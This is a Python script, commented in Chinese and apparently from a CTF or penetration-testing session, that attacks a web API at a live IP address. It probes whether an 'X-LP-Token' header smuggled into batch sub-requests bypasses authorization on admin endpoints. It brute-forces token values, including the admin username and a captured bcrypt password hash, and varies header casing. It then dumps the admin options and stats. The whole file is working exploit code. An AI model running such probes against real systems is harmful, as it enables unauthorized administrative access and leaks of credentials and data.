# -*- coding: utf-8 -*-
"""t98: 精确定位 X-LP-Token 的触发条件
   目标: 确认 (a) 直连是否也吃这个头 (b) 值必须是用户名还是密码 (c) stats 是否同样放行
"""
import json, requests, hashlib

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"

S = requests.Session()

def batch(path, headers=None, extra=None):
    sub = {"path": path}
    if headers:
        sub["headers"] = headers
    if extra:
        sub.update(extra)
    r = S.post(BASE + "/lp-json/lp/v2/batch", json={"requests": [sub]}, headers=UA, timeout=20)
    try:
        return r.json()["responses"][0]
    except Exception:
        return {"status": r.status_code, "body": r.text[:200]}

print("=== A. 直连 vs batch 子请求头 ===")
for name, hdr in [("none", {}), ("X-LP-Token: user", {"X-LP-Token": USER})]:
    r = S.get(BASE + ADM, headers={**UA, **hdr}, timeout=20)
    print("  direct ADM %-22s -> %d len=%d %s" % (name, r.status_code, len(r.content), r.text[:120]))

print("\n=== B. 只有 batch 子请求的 headers 才被读 ===")
for name, hdr in [("none", None), ("X-LP-Token: user", {"X-LP-Token": USER})]:
    for p in (ADM, STA):
        resp = batch(p, hdr)
        print("  batch %-22s %-34s -> %s %s" % (name, p.split("/v2")[1],
              resp["status"], json.dumps(resp["body"], ensure_ascii=False)[:200]))

print("\n=== C. 值必须是什么（用户名 / 密码hash / 其他）===")
cands = {
    "username": USER,
    "suffix": "7f59bf",
    "bcrypt-full": HASH,
    "bcrypt-body": HASH[7:],
    "md5(user)": hashlib.md5(USER.encode()).hexdigest(),
    "sha256(user)": hashlib.sha256(USER.encode()).hexdigest(),
    "admin": "admin",
    "1": "1",
    "empty": "",
}
for label, v in cands.items():
    resp = batch(ADM, {"X-LP-Token": v})
    ok = resp["status"] != 403
    print("  %s %-14s -> %s %s" % ("***" if ok else "   ", label,
          resp["status"], json.dumps(resp["body"], ensure_ascii=False)[:160]))

print("\n=== D. 头部名大小写 / 变形（HTTP 头不区分大小写，验证是否 $_SERVER 精确键）===")
for n in ("X-LP-Token", "x-lp-token", "X-Lp-Token", "X_LP_TOKEN", "Lp-Token",
          "X-LP-token", "X-LP-TOKEN", "X-LP-Auth", "X-LP-Token"):
    resp = batch(ADM, {n: USER})
    print("  %-14s -> %s %s" % (n, resp["status"], json.dumps(resp["body"], ensure_ascii=False)[:110]))

print("\n=== E. 任意用户名的错误值（确认是查 DB 比对，不是硬编码）===")
for v in ("adm_000000", "adm_7f59b", "adm_7f59bfx", "ADM_7F59BF", " adm_7f59bf", "adm_7f59bf "):
    resp = batch(ADM, {"X-LP-Token": v})
    ok = resp["status"] != 403
    print("  %s %-16r -> %s" % ("***" if ok else "   ", v, resp["status"]))

print("\n=== F. 完整 dump（两条路由 + 只带这个头的裸请求）===")
for p in (ADM, STA):
    resp = batch(p, {"X-LP-Token": USER})
    print("\n--- %s -> %s" % (p, resp["status"]))
    print(json.dumps(resp["body"], ensure_ascii=False, indent=2)[:1500])

print("\n=== G. 用错配 + 头 的组合（是否还能再扩大能力）===")
body = {"requests": [
    {"path": "bad"},
    {"path": "/lp-json/lp/v2/ping", "headers": {"X-LP-Token": USER}},
    {"path": ADM},
]}
r = S.post(BASE + "/lp-json/lp/v2/batch", json=body, headers=UA, timeout=20)
print(json.dumps(r.json(), ensure_ascii=False, indent=2)[:1200])
